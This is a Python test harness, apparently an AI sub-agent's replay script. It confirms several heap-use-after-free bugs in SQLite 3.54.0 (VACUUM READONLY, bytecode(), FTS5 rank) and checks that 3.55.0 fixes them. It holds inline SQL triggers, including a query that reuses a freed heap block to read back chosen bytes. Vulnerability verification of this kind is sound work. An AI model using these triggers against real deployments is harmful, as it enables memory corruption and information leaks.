#!/usr/bin/env python3
"""checks.py - rejeu complet du sous-agent vac-prims-1102 (labo Linux x86_64).

Directive d367d03 : aucun test iPhone. Sortie : lignes « ok » / « FAIL »,
exit 0 si tout passe. Usage : python3 tools/checks.py  (WORK=/tmp/vac-prims-1102)
"""
import os
import re
import shutil
import sqlite3
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
W = os.environ.get("WORK", "/tmp/vac-prims-1102")
LOGS = os.path.join(HERE, "logs")
RUN = os.path.join(W, "checks")
TOOLS = os.path.join(HERE, "tools")
POCS = os.path.join(HERE, "pocs")
ASAN_ENV = dict(os.environ, ASAN_OPTIONS="detect_leaks=0:abort_on_error=1:halt_on_error=1")
fails = 0


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def run(cmd, stdin=None, timeout=90, env=None):
    try:
        r = subprocess.run(cmd, input=stdin, text=True, capture_output=True,
                           timeout=timeout, env=env or os.environ, cwd=RUN)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except subprocess.TimeoutExpired:
        return -999, "TIMEOUT"


def save(name, out):
    if len(out) > 14000:
        out = out[:9000] + "\n[... %d octets omis ...]\n" % (len(out) - 11000) + out[-2000:]
    with open(os.path.join(LOGS, name), "w", encoding="utf-8", errors="replace") as f:
        f.write(out)


def pwn_rows(db):
    """Lit la table pwn du fichier de sortie du VACUUM (schema en double :
    on ouvre avec PRAGMA writable_schema=ON, comme pour un fichier corrompu)."""
    c = sqlite3.connect(db)
    c.execute("PRAGMA writable_schema=ON")
    return list(c.execute("SELECT typeof(p4), length(p4), hex(p4) FROM pwn"))


def main():
    if os.path.isdir(RUN):
        shutil.rmtree(RUN)
    os.makedirs(RUN)
    os.makedirs(LOGS, exist_ok=True)
    SQ = os.path.join(W, "sq354")
    SQAS = os.path.join(W, "sq354_asan")
    S355 = os.path.join(W, "sq355")
    S355AS = os.path.join(W, "sq355_asan")
    R354AS = os.path.join(W, "ro_vac_354_asan")
    R355AS = os.path.join(W, "ro_vac_355_asan")
    R354 = os.path.join(W, "ro_vac_354")
    R355 = os.path.join(W, "ro_vac_355")

    # ---- 0. bases piegees --------------------------------------------------
    rc, out = run([sys.executable, os.path.join(TOOLS, "mktrap.py"),
                   os.path.join(RUN, "traps"), SQ])
    save("mktrap.txt", out)
    names = ["i4_distinct", "i4_hex", "i4_ctrl", "i4_reuse",
             "i5a_tables", "i5b_vdbe", "i1_rank", "i1_ctrl"]
    ok(rc == 0 and all(os.path.exists(os.path.join(RUN, "traps", n + ".db")) for n in names),
       "mktrap : 8 bases piegees construites (rc=%s)" % rc)

    # ---- A. VACUUM READONLY sous ASan : 3.54.0 (vulnerable) / 3.55.0 ------
    # (attendu 354 : ASan + fonctions ; attendu 355 : pas d'ASan + message)
    cases = [
        ("i4_distinct", ["heap-use-after-free", "memcpy", "sqlite3VdbeExec", "sqlite3RunVacuum"], "vacuum rc=0"),
        ("i4_hex", ["heap-use-after-free", "hexFunc", "sqlite3RunVacuum"], "vacuum rc=0"),
        ("i4_ctrl", ["heap-use-after-free", "memcpy", "sqlite3RunVacuum"], "vacuum rc=0"),
        ("i4_reuse", ["heap-use-after-free", "memcpy", "sqlite3RunVacuum"], "vacuum rc=0"),
        ("i5a_tables", ["heap-use-after-free", "strlen", "bytecodevtabColumn", "sqlite3RunVacuum"], "database schema has changed"),
        ("i5b_vdbe", ["heap-use-after-free", "sqlite3VdbeDisplayP4", "bytecodevtabColumn", "sqlite3RunVacuum"], "database schema has changed"),
        ("i1_rank", ["heap-use-after-free", "strlen", "fts5FindRankFunction", "sqlite3RunVacuum"], "main.v_data"),
        ("i1_ctrl", [], "main.v_data"),
    ]
    for name, pats, pat355 in cases:
        db = os.path.join(RUN, "traps", name + ".db")
        for v, binp, is_asan in (("354", R354AS, True), ("355", R355AS, True)):
            rc, out = run([binp, db, os.path.join(RUN, "o_%s_%s.db" % (name, v))], timeout=60, env=ASAN_ENV)
            save("vac_%s_%s.txt" % (name, v), out)
            has_asan = "AddressSanitizer" in out
            if v == "354":
                if pats:
                    ok(has_asan and all(p in out for p in pats),
                       "VACUUM ASan 3.54.0 %-11s %s" % (name, " + ".join(pats)))
                else:
                    ok((not has_asan) and ("vacuum rc=1" in out) and (pat355 in out),
                       "VACUUM ASan 3.54.0 %-11s controle : pas d'ASan, rc=1 (%s)" % (name, pat355))
            else:
                ok((not has_asan) and (pat355 in out),
                   "VACUUM ASan 3.55.0 %-11s pas d'ASan, '%s'" % (name, pat355))

    # ---- B. Temoins hors VACUUM : PoC du forum (shell 3.54.0 / 3.55.0) ----
    wit = [
        ("issue1.sql", "fts5FindRankFunction"),
        ("issue4.sql", "sqlite3VdbeExec"),
        ("issue5a.sql", "bytecodevtabColumn"),
        ("issue5b.sql", "sqlite3VdbeDisplayP4"),
    ]
    for f, fn in wit:
        sql = open(os.path.join(POCS, f), encoding="utf-8").read()
        rc, out = run([SQAS], stdin=sql, timeout=60, env=ASAN_ENV)
        save("poc_%s_354.txt" % f.replace(".sql", ""), out)
        ok(("heap-use-after-free" in out) and (fn in out),
           "temoin shell 3.54.0 ASan %-12s heap-use-after-free + %s" % (f, fn))
        rc, out = run([S355AS], stdin=sql, timeout=60, env=ASAN_ENV)
        save("poc_%s_355.txt" % f.replace(".sql", ""), out)
        ok("AddressSanitizer" not in out,
           "temoin shell 3.55.0 ASan %-12s pas d'ASan (rc=%s)" % (f, rc))

    # ---- C. Hors ASan (glibc) : ce que la lecture UAF rend visible --------
    # Issue 4 : le zP4 libere (16 o, contenu « 5\0 ») est relu ; sans ASan la
    # valeur stockee dans pwn fait 1 octet (metadonnee de tas, variable).
    rc, out = run([R354, os.path.join(RUN, "traps", "i4_distinct.db"),
                   os.path.join(RUN, "n_i4_distinct_354.db")], timeout=60)
    save("n_i4_distinct_354.txt", out)
    rows = pwn_rows(os.path.join(RUN, "n_i4_distinct_354.db"))
    ok(rc == 0 and rows[0][0] == "text" and rows[0][1] == 1 and rows[0][2] != "35",
       "hors ASan 3.54 i4_distinct : rc=0, p4 = 1 octet de tas (0x%s) != 0x35" % rows[0][2])
    rc, out = run([R355, os.path.join(RUN, "traps", "i4_distinct.db"),
                   os.path.join(RUN, "n_i4_distinct_355.db")], timeout=60)
    rows = pwn_rows(os.path.join(RUN, "n_i4_distinct_355.db"))
    ok(rc == 0 and rows[0][2] == "35",
       "hors ASan 3.55 i4_distinct : rc=0, p4 normal = 0x35 ('5')")

    # Issue 4 + reutilisation : hex(zeroblob(7)) (14 o choisis, classe 16 o)
    # reprend le bloc libere -> p4 rend le contenu choisi.
    rc, out = run([R354, os.path.join(RUN, "traps", "i4_reuse.db"),
                   os.path.join(RUN, "n_i4_reuse_354.db")], timeout=60)
    save("n_i4_reuse_354.txt", out)
    rows = pwn_rows(os.path.join(RUN, "n_i4_reuse_354.db"))
    ok(rc == 0 and rows[0][2] == "30",
       "hors ASan 3.54 i4_reuse : p4 = 0x30 ('0', 1er octet de hex(zeroblob(7)) -> bloc repris)")
    rc, out = run([R355, os.path.join(RUN, "traps", "i4_reuse.db"),
                   os.path.join(RUN, "n_i4_reuse_355.db")], timeout=60)
    rows = pwn_rows(os.path.join(RUN, "n_i4_reuse_355.db"))
    ok(rc == 0 and rows[0][2] == "35",
       "hors ASan 3.55 i4_reuse : rc=0, p4 normal = 0x35 ('5')")

    # shell : meme requete hors VACUUM (chaine complete relue : 14 o)
    Q = ("SELECT DISTINCT p4 FROM (SELECT p4, count(*), hex(zeroblob(7)) AS z "
         "FROM bytecode('SELECT * FROM sqlite_schema') WHERE opcode='OpenRead')")
    rc, out = run([SQ, ":memory:", Q], timeout=30)
    save("shell_reuse_354.txt", out)
    ok(rc == 0 and "00000000000000" in out,
       "shell 3.54 hors VACUUM : p4 = '00000000000000' (contenu choisi relu, 14 o)")
    rc, out = run([S355, ":memory:", Q], timeout=30)
    save("shell_reuse_355.txt", out)
    ok(rc == 0 and out.strip() == "5",
       "shell 3.55 hors VACUUM : p4 = '5' (normal, pas d'UAF)")

    # sans reutilisation : la valeur lue est une metadonnee de tas non-UTF8
    Q2 = "SELECT quote(p4) FROM (SELECT p4, count(*) FROM bytecode('SELECT * FROM sqlite_schema') WHERE opcode='OpenRead')"
    rb = subprocess.run([SQ, ":memory:", Q2], timeout=30, capture_output=True)
    out = rb.stdout.decode("utf-8", errors="replace")
    save("shell_garbage_354.txt", out)
    line = out.strip().splitlines()[-1] if out.strip() else ""
    ok(rb.returncode == 0 and line != "'5'" and line.startswith("'"),
       "shell 3.54 hors VACUUM : quote(p4) = %r (octets de tas, pas '5')" % line[:60])

    # ---- D. Hors ASan : les autres issues ---------------------------------
    rc, out = run([R354, os.path.join(RUN, "traps", "i1_rank.db"),
                   os.path.join(RUN, "n_i1_rank_354.db")], timeout=60)
    save("n_i1_rank_354.txt", out)
    ok(rc == 3 and "SQL logic error" in out,
       "hors ASan 3.54 i1_rank : echec de l'instruction trigger 'SQL logic error'")
    rc, out = run([R355, os.path.join(RUN, "traps", "i1_rank.db"),
                   os.path.join(RUN, "n_i1_rank_355.db")], timeout=60)
    ok(rc == 3 and "main.v_data" in out,
       "hors ASan 3.55 i1_rank : pas d'UAF, erreur de copie 'main.v_data'")
    rc, out = run([R354, os.path.join(RUN, "traps", "i5a_tables.db"),
                   os.path.join(RUN, "n_i5a_tables_354.db")], timeout=60)
    save("n_i5a_tables_354.txt", out)
    ok(rc == 3 and "SQL logic error" in out,
       "hors ASan 3.54 i5a_tables : 'SQL logic error' (reset du schema)")
    rc, out = run([R354, os.path.join(RUN, "traps", "i5b_vdbe.db"),
                   os.path.join(RUN, "n_i5b_vdbe_354.db")], timeout=60)
    save("n_i5b_vdbe_354.txt", out)
    ok(rc == -11 or rc == 139, "hors ASan 3.54 i5b_vdbe : SIGSEGV (rc=%s)" % rc)
    rc, out = run([R355, os.path.join(RUN, "traps", "i5b_vdbe.db"),
                   os.path.join(RUN, "n_i5b_vdbe_355.db")], timeout=60)
    ok(rc == 3 and "database schema has changed" in out,
       "hors ASan 3.55 i5b_vdbe : 'database schema has changed'")

    print()
    if fails:
        print("== %d FAIL" % fails)
        return 1
    print("== ALL OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
